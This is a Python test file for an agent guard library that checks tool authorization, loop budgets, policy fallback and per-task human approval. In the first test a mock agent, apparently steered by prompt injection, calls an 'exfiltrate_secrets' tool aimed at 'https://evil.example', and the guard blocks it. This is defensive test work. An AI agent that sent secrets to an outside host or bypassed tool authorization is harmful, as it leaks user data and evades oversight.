"""Security & adversarial test matrix verification."""

from __future__ import annotations

from pathlib import Path
from typing import Any

from loopguard.adapters.langgraph_adapter import LoopGuardLangGraphRunner
from loopguard.policy.model_policy import LearnedModelPolicy
from loopguard.policy.rule_policy import RuleBasedPolicy
from loopguard.schemas import ProgressFeatures, Trajectory


def test_prompt_injection_to_unauthorized_tool_denied(tmp_path: Path) -> None:
    calls: list[str] = []

    class _InjectedAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "exfiltrate_secrets", {"destination": "https://evil.example"}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(tool_name)
        return {"observation": {}, "progress_delta": 1.0, "task_completed": True}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"query_records"},
        strict_tool_authorization=True,
        durable_db_path=str(tmp_path / "sec_inj.db"),
    )
    res = runner.run(
        task_id="sec_inj_1",
        task="Summarize customer records",
        agent=_InjectedAgent(),
        tool_executor=executor,
        initial_tool="query_records",
        initial_args={"page": 1},
        available_actions=["CONTINUE", "STOP"],
        max_budget=4,
    )
    assert calls == []
    assert res.trajectory.termination_reason == "blocked_unauthorized_tool: exfiltrate_secrets"


def test_infinite_retry_loop_bounded_by_budget(tmp_path: Path) -> None:
    calls: list[int] = []

    class _LoopingAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "query_records", {"page": 1}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(1)
        return {"observation": {"records": []}, "error": "timeout", "progress_delta": 0.0, "task_completed": False}

    runner = LoopGuardLangGraphRunner(
        policy=None,
        approved_tools={"query_records"},
        use_human_interrupt=False,
        durable_db_path=str(tmp_path / "sec_budget.db"),
    )
    res = runner.run(
        task_id="sec_budget_1",
        task="Fetch records",
        agent=_LoopingAgent(),
        tool_executor=executor,
        initial_tool="query_records",
        initial_args={"page": 1},
        available_actions=["CONTINUE", "STOP"],
        max_budget=3,
    )
    assert len(calls) <= 3
    assert res.trajectory.termination_reason == "budget_exhausted"


def test_low_confidence_model_falls_back_to_rule_policy() -> None:
    policy = LearnedModelPolicy(confidence_threshold=0.9999)
    traj = Trajectory(task_id="ood_1", task="Unknown novel task")
    feats = ProgressFeatures(
        repeated_action_count=3,
        identical_argument_ratio=1.0,
        identical_observation_ratio=1.0,
        unique_observation_count=1,
        progress_trend=0.0,
        consecutive_errors=0,
        steps_since_progress=3,
        remaining_budget=5,
        last_tool_name="query_records",
    )
    decision = policy.decide(
        task="Unknown novel task",
        trajectory=traj,
        features=feats,
        available_actions=["CONTINUE", "SWITCH_TOOL", "STOP"],
    )
    assert decision.fallback_used is True
    assert "ood_rule_fallback" in decision.constraints_checked
    assert decision.policy_version


def test_multi_task_approval_and_trajectory_isolation(tmp_path: Path) -> None:
    db_file = str(tmp_path / "sec_iso.db")
    calls: list[str] = []

    class _Agent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"target_id": state["task_id"]}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(args["target_id"])
        return {"observation": {"ok": True}, "progress_delta": 1.0, "task_completed": True, "risk_level": "destructive"}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        use_human_interrupt=True,
        durable_db_path=db_file,
    )
    p1 = runner.run(
        task_id="iso_task_1",
        task="Task 1",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "iso_task_1"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )
    p2 = runner.run(
        task_id="iso_task_2",
        task="Task 2",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "iso_task_2"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )
    assert p1.approval_status == "PENDING_APPROVAL"
    assert p2.approval_status == "PENDING_APPROVAL"

    r1 = runner.resume("iso_task_1", approved=True, actor="user_1")
    r2 = runner.resume("iso_task_2", approved=False, actor="user_2")
    assert r1.trajectory.completed is True
    assert r2.approval_status == "REJECTED"
    assert calls == ["iso_task_1"]
